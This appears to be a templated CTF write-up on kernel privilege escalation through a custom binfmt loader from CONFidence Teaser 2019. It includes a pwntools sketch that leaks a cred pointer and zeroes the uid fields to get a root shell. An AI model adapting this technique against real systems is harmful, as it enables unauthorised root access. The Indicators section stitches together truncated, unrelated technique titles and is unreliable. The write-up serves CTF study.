# CTF Pwn - Kernel Exploitation Techniques - Custom binfmt Loader OOB Read + clear user for Privesc (CONFidence Teaser 2019)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A41B9FEAB8041167`
> Repository: ljagiello/ctf-skills
> Original path: ctf-pwn/kernel-techniques.md
> Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/kernel-techniques.md#userfaultfd-race-stabilization
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** CTF Skills
**Difficulty:** 

## Description

(p4fmt): Kernel module p4fmt.ko registers a new binfmt handler for files starting with "P4". The loader reads a user-controlled header: {magic, version, arg, load_count, header_offset, entry} followed by load_count {addr, length, offset} entries. Two missing checks make this a full privesc primitive: header_offset is used unvalidated as a pointer offset into bprm->buf[] (OOB read of the kernel-side linux_binprm struct, including struct cred *cred), and loads[i].addr | 8 selects a branch that calls _clear_user(addr, length) with fully attacker-controlled arguments — an arbitrary zeroing primitive that runs *before* install_exec_creds() commits bprm->cred.

## Concept

(p4fmt): Kernel module p4fmt.ko registers a new binfmt handler for files starting with "P4". The loader reads a user-controlled header: {magic, version, arg, load_count, header_offset, entry} followed by load_count {addr, length, offset} entries. Two missing checks make this a full privesc primitive: header_offset is used unvalidated as a pointer offset into bprm->buf[] (OOB read of the kernel-side linux_binprm struct, including struct cred *cred), and loads[i].addr | 8 selects a branch that calls _clear_user(addr, length) with fully attacker-controlled arguments — an arbitrary zeroing primitive that runs *before* install_exec_creds() commits bprm->cred.

## Objective

Apply the documented Custom binfmt Loader OOB Read + clear user for Privesc (CONFidence Teaser 2019) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently reproduced or executed in a challenge environment.

## Indicators

- userfaultfd (uffd) makes kernel race conditions deterministic by pausing execution at page faults.
- userfaultfd Race Stabilization
- When KASLR is disabled (or layout is known) and the kernel uses initramfs:
- Leak via Kernel Panic
- (cornelslop): Kernel module has a TOCTOU race between check and delete paths, but the window is too narrow to hit reliably. Extend the race window from milliseconds to dozens of se
- Race Window Extension via MADV DONTNEED + mprotect (DiceCTF 2026)
- (cornelslop): Vulnerable object is in a dedicated SLUB cache (not kmalloc-*), preventing standard same-cache reclaim after a double-free. Force pages out of the dedicated cache int
- Cross-Cache Attack via CPU-Split Strategy (DiceCTF 2026)
- (cornelslop): After reclaiming a freed page as a PTE (page table entry) page, overlap an anonymous writable mapping and a read-only file mapping so both are backed by the same phys
- PTE Overlap Primitive for File Write (DiceCTF 2026)
- Kernel module calls set_fs(KERNEL_DS) to access userspace pointers, but if a subsequent file open fails, it returns without restoring the old addr_limit. Force the failure by makin
- Kernel addr limit Bypass via Failed File Open (Midnight Sun CTF 2018)
- (p4fmt): Kernel module p4fmt.ko registers a new binfmt handler for files starting with "P4". The loader reads a user-controlled header: {magic, version, arg, load_count, header_off
- Custom binfmt Loader OOB Read + clear user for Privesc (CONFidence Teaser 2019)

## Tools

file, python, pwntools

## Phases

### analysis: Recognize Custom binfmt Loader OOB Read + clear user for Privesc (CONFidence Teaser 2019)

(p4fmt): Kernel module p4fmt.ko registers a new binfmt handler for files starting with "P4". The loader reads a user-controlled header: {magic, version, arg, load_count, header_offset, entry} followed by load_count {addr, length, offset} entries. Two missing checks make this a full privesc primitive: header_offset is used unvalidated as a pointer offset into bprm->buf[] (OOB read of the kernel-side linux_binprm struct, including struct cred *cred), and loads[i].addr | 8 selects a branch that calls _clear_user(addr, length) with fully attacker-controlled arguments — an arbitrary zeroing primitive that runs *before* install_exec_creds() commits bprm->cred.

### exploitation: Custom binfmt Loader OOB Read + clear user for Privesc (CONFidence Teaser 2019)

Apply the documented custom binfmt loader oob read + clear user for privesc (confidence teaser 2019) technique with challenge-specific parameters and inspect the result.

```python
from pwn import *

# Stage 1: leak bprm->cred via OOB header_offset into the kernel-side linux_binprm buffer.
# load_count=5, header_offset=0x80-0x18 -> loads[] parsed from fields past bprm->buf.
leak = b'P4' + p8(0) + p8(1) + p32(5) + p64(0x80 - 0x18) + p64(0)
# Execute -> dmesg "vm_mmap(..., length=, ...)" reveals the cred pointer.

# Stage 2: zero uid/gid/suid/sgid/euid/egid/fsuid/fsgid in bprm->cred via clear_user.
# arg=1 with load entries whose addr has bit 3 set -> kernel calls _clear_user(addr, length).
cred = 0xffff...          # from leak
entries  = p64(0x7000000 | 7) + p64(0x1000) + p64(0)            # mmap RWX page for shellcode
entries += p64((cred + 0x10) | 8) + p64(0x48) + p64(0)          # clear_user(cred->uid..fsgid)
binary   = b'P4' + p8(0) + p8(1) + p32(2) + p64(0x18) + p64(0x7000090) + entries
binary   = binary.ljust(0x7000090 & 0xfff, b'\x00') + asm(shellcraft.sh())
# exec -> install_exec_creds sees a cred with uid=0 -> root shell (drop_privileges bypass)
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-pwn/kernel-techniques.md`
- Commit: `b616f89fcc3ffe8a40fbb086429a3db2a3df0b32`
- URL: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/kernel-techniques.md#userfaultfd-race-stabilization
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/kernel-techniques.md
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/kernel-techniques.md#leak-via-kernel-panic
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/kernel-techniques.md#race-window-extension-via-madv-dontneed-mprotect-dicectf-2026
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/kernel-techniques.md#cross-cache-attack-via-cpu-split-strategy-dicectf-2026
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/kernel-techniques.md#pte-overlap-primitive-for-file-write-dicectf-2026
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/kernel-techniques.md#kernel-addr-limit-bypass-via-failed-file-open-midnight-sun-ctf-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/kernel-techniques.md#custom-binfmt-loader-oob-read-clear-user-for-privesc-confidence-teaser-2019

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
